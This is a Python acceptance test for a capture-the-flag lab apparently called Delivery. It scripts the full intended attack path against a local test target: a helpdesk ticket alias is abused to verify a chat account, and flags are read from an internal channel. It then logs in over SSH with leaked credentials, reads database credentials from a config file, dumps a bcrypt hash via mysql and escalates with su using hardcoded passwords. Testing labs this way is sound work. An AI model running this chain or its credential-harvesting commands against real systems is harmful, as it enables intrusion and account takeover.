#!/usr/bin/env python3
"""Network-only end-to-end acceptance for the Delivery target.

The test never uses docker exec, bind mounts, container filesystems, or the
release manifest to read a target-side Flag. The manifest is used only as the
expected answer set.
"""
from __future__ import annotations

import json
import os
import re
import time
from pathlib import Path
from urllib.parse import urlparse, parse_qs, urljoin

import bcrypt
import paramiko
import requests
from bs4 import BeautifulSoup

HELPDESK = os.environ.get("DELIVERY_HELPDESK_URL", "http://helpdesk.delivery.trytopwn.test")
MATTERMOST = os.environ.get("DELIVERY_MATTERMOST_URL", "http://delivery.trytopwn.test:8065")
SSH_PORT = int(os.environ.get("DELIVERY_SSH_PORT", "2222"))
TICKET_EMAIL = "delivery-e2e@example.net"
MM_USER = "deliverye2e"
MM_PASSWORD = "E2E-Player-Password-2026!"
SSH_USER_PASSWORD = "Youve_G0t_Mail!"
ROOT_PASSWORD = "PleaseSubscribe!21"
MANIFEST = Path(os.environ.get("DELIVERY_RELEASE_MANIFEST", "labs/delivery/flags/releases/0.1.0.json"))


def require(condition, message):
    if not condition:
        raise AssertionError(message)


def wait_for(url, timeout=180):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            response = requests.get(url, timeout=5)
            if response.ok:
                return response
            last = "HTTP %s" % response.status_code
        except Exception as exc:
            last = type(exc).__name__
        time.sleep(2)
    raise AssertionError("service did not become ready: %s (%s)" % (url, last))


def parse_hidden(form):
    data = {}
    for field in form.select('input[type="hidden"][name]'):
        data[field["name"]] = field.get("value", "")
    return data


def create_ticket():
    session = requests.Session()
    deadline = time.time() + 180
    response = None
    while time.time() < deadline:
        try:
            response = session.get(HELPDESK + "/open.php", timeout=5)
            if response.ok:
                break
        except requests.RequestException:
            pass
        time.sleep(2)
    require(response is not None and response.ok, "osTicket guest form did not become ready")
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.select_one("form#ticketForm")
    require(form is not None, "osTicket guest ticket form missing")
    data = parse_hidden(form)
    data.update({
        "a": "open",
        "name": "Delivery E2E Learner",
        "email": TICKET_EMAIL,
        "subject": "Delivery E2E support request",
        "message": "Please confirm the delivery status for reference E2E-2026.",
    })
    topic = form.select_one('select[name="topicId"]')
    if topic:
        options = [o.get("value") for o in topic.select("option") if o.get("value")]
        require(options, "osTicket has no public help topic")
        data["topicId"] = options[0]
    for element in form.select("input[name], textarea[name], select[name]"):
        name = element.get("name")
        if not name or name in data or name in ("captcha",):
            continue
        if element.name == "textarea":
            data[name] = "Delivery E2E message"
        elif element.name == "select":
            options = [o.get("value") for o in element.select("option") if o.get("value")]
            if options:
                data[name] = options[0]
        elif element.get("type") not in ("submit", "button", "reset", "file"):
            data[name] = element.get("value", "Delivery E2E")

    # osTicket deliberately randomizes dynamic form input names per session.
    # Bind required values through their visible labels instead of assuming
    # static POST keys such as "email" or "message".
    for label in form.select("label"):
        label_text = label.get_text(" ", strip=True).lower()
        control = label.find(["input", "textarea", "select"])
        if control is None and label.get("for"):
            control = form.find(id=label.get("for"))
        if control is None or not control.get("name"):
            continue
        field_name = control["name"]
        if "email address" in label_text:
            data[field_name] = TICKET_EMAIL
        elif "full name" in label_text:
            data[field_name] = "Delivery E2E Learner"
        elif "issue summary" in label_text or "subject" in label_text:
            data[field_name] = "Delivery E2E support request"
        elif "describe your issue" in label_text or "message" in label_text:
            data[field_name] = "Please confirm the delivery status for reference E2E-2026."

    response = session.post(HELPDESK + "/open.php", data=data, timeout=30)
    require(response.ok, "osTicket ticket submission failed: HTTP %s" % response.status_code)
    soup = BeautifulSoup(response.text, "html.parser")
    alias = soup.select_one(".ticket-reply-address strong")
    require(alias is not None, "ticket alias missing: " + soup.get_text(" ", strip=True)[-1000:])
    address = alias.get_text(strip=True)
    match = re.fullmatch(r"([0-9]+)@delivery\.trytopwn\.test", address, re.I)
    require(match is not None, "unexpected generated ticket alias: %s" % address)
    return session, match.group(1), address


def register_mattermost(alias):
    payload = {
        "email": alias,
        "username": MM_USER,
        "password": MM_PASSWORD,
        "first_name": "Delivery",
        "last_name": "Learner",
    }
    response = requests.post(MATTERMOST + "/api/v4/users", json=payload, timeout=30)
    require(response.status_code in (200, 201), "Mattermost registration failed: HTTP %s %s" % (response.status_code, response.text[:250]))
    user = response.json()
    require(user.get("email") == alias, "Mattermost did not register the generated ticket alias")
    return user["id"]


def ticket_thread(session, ticket_number, timeout=90):
    response = session.get(HELPDESK + "/login.php", timeout=15)
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.select_one("form#clientLogin")
    require(form is not None, "osTicket ticket status form missing")
    data = parse_hidden(form)
    data.update({"lemail": TICKET_EMAIL, "lticket": ticket_number})
    response = session.post(HELPDESK + "/login.php", data=data, allow_redirects=True, timeout=20)
    require(response.ok, "osTicket ticket status login failed: HTTP %s" % response.status_code)
    deadline = time.time() + timeout
    while time.time() < deadline:
        page = session.get(HELPDESK + "/tickets.php", timeout=15)
        candidates = [page.text] if page.ok else []
        if page.ok:
            soup = BeautifulSoup(page.text, "html.parser")
            for link in soup.select("a[href]"):
                href = link.get("href", "")
                if "tickets.php?id=" in href:
                    detail = session.get(urljoin(HELPDESK + "/", href), timeout=15)
                    if detail.ok:
                        candidates.append(detail.text)
        for html in candidates:
            if "do_verify_email" in html:
                return html
        time.sleep(2)
    raise AssertionError("Mattermost verification email did not appear in the real osTicket ticket thread")


def verify_mattermost_email(thread_html):
    soup = BeautifulSoup(thread_html, "html.parser")
    links = [a.get("href", "") for a in soup.select("a[href]")]
    link = next((value for value in links if "do_verify_email" in value), None)
    if not link:
        match = re.search(r"(https?://[^\s\"'<>]*do_verify_email[^\s\"'<>]*)", thread_html)
        link = match.group(1) if match else None
    require(link is not None, "verification URL not found in ticket thread")
    parsed = urlparse(link)
    token = parse_qs(parsed.query).get("token", [None])[0]
    require(token, "verification URL contains no token")
    response = requests.post(MATTERMOST + "/api/v4/users/email/verify", json={"token": token}, timeout=20)
    require(response.status_code in (200, 201), "Mattermost email verification failed: HTTP %s" % response.status_code)


def mattermost_channel_flag(user_id, expected_flag):
    response = requests.post(MATTERMOST + "/api/v4/users/login", json={
        "login_id": MM_USER,
        "password": MM_PASSWORD,
    }, timeout=20)
    require(response.ok, "Mattermost login failed after email verification")
    token = response.headers.get("Token")
    require(token, "Mattermost login returned no session token")
    headers = {"Authorization": "Bearer " + token}
    team_response = requests.get(MATTERMOST + "/api/v4/teams/name/delivery", headers=headers, timeout=20)
    require(team_response.ok, "Mattermost Delivery team unavailable")
    team = team_response.json()
    join = requests.post(MATTERMOST + "/api/v4/teams/%s/members" % team["id"], headers=headers,
                         json={"team_id": team["id"], "user_id": user_id}, timeout=20)
    require(join.status_code in (200, 201, 400), "could not join public Delivery team")
    channels_response = requests.get(MATTERMOST + "/api/v4/teams/%s/channels" % team["id"], headers=headers, timeout=20)
    require(channels_response.ok, "Mattermost channels unavailable")
    channel = next((item for item in channels_response.json() if item.get("name") == "internal"), None)
    require(channel is not None, "Internal channel missing")
    join_channel = requests.post(MATTERMOST + "/api/v4/channels/%s/members" % channel["id"], headers=headers,
                                 json={"user_id": user_id}, timeout=20)
    require(join_channel.status_code in (200, 201, 400), "could not join public Internal channel")
    posts_response = requests.get(MATTERMOST + "/api/v4/channels/%s/posts?per_page=100" % channel["id"],
                                  headers=headers, timeout=20)
    require(posts_response.ok, "could not read Internal channel posts")
    messages = [post.get("message", "") for post in posts_response.json().get("posts", {}).values()]
    require(any(expected_flag in message for message in messages), "Web Flag not found in the real Internal channel")
    return token


def ssh_command(client, command):
    _, stdout, stderr = client.exec_command(command, timeout=20)
    output = stdout.read().decode("utf-8", "replace").strip()
    error = stderr.read().decode("utf-8", "replace").strip()
    status = stdout.channel.recv_exit_status()
    require(status == 0, "SSH command failed: %s" % error[:250])
    return output


def ssh_stages(expected_user_flag, expected_root_flag):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect("127.0.0.1", port=SSH_PORT, username="maildeliverer",
                   password=SSH_USER_PASSWORD, timeout=20, banner_timeout=20)
    try:
        user_flag = ssh_command(client, "cat /home/maildeliverer/user.txt")
        require(user_flag == expected_user_flag, "SSH User Flag mismatch")

        config_text = ssh_command(client, "cat /opt/mattermost/config/config.json")
        config = json.loads(config_text)
        dsn = config["SqlSettings"]["DataSource"]
        match = re.match(r"([^:]+):([^@]+)@tcp\(127\.0\.0\.1:3306\)/mattermost", dsn)
        require(match is not None, "Mattermost database DSN not exposed in config")
        db_user, db_password = match.groups()
        query = "mysql -h127.0.0.1 -u%s -p'%s' mattermost -Nse \"SELECT Password FROM Users WHERE Username='root' LIMIT 1\"" % (db_user, db_password)
        root_hash = ssh_command(client, query)
        require(root_hash.startswith("$2"), "Mattermost root bcrypt hash not found")
        require(bcrypt.checkpw(ROOT_PASSWORD.encode(), root_hash.encode()), "Mattermost root hash does not match the documented password")

        channel = client.get_transport().open_session()
        channel.get_pty()
        channel.exec_command("su - root -c 'cat /root/root.txt'")
        time.sleep(1)
        if channel.recv_ready():
            channel.recv(4096)
        channel.send(ROOT_PASSWORD + "\n")
        output = b""
        deadline = time.time() + 15
        while time.time() < deadline:
            if channel.recv_ready():
                output += channel.recv(4096)
            if channel.exit_status_ready():
                break
            time.sleep(0.2)
        if channel.recv_ready():
            output += channel.recv(4096)
        text = output.decode("utf-8", "replace")
        require(expected_root_flag in text, "Root Flag not obtained through su")
    finally:
        client.close()


def main():
    manifest = json.loads(MANIFEST.read_text(encoding="utf-8"))
    flags = manifest["flags"]
    require(set(flags) == {"web", "user", "root"}, "release manifest must contain web/user/root Flags")
    wait_for(MATTERMOST + "/api/v4/system/ping")
    wait_for(HELPDESK + "/")
    session, ticket_number, alias = create_ticket()
    user_id = register_mattermost(alias)
    thread = ticket_thread(session, ticket_number)
    verify_mattermost_email(thread)
    mattermost_channel_flag(user_id, flags["web"])
    ssh_stages(flags["user"], flags["root"])
    print("PASS: guest ticket -> genuine email verification -> Internal Web Flag -> SSH User Flag -> bcrypt/root Flag")


if __name__ == "__main__":
    main()
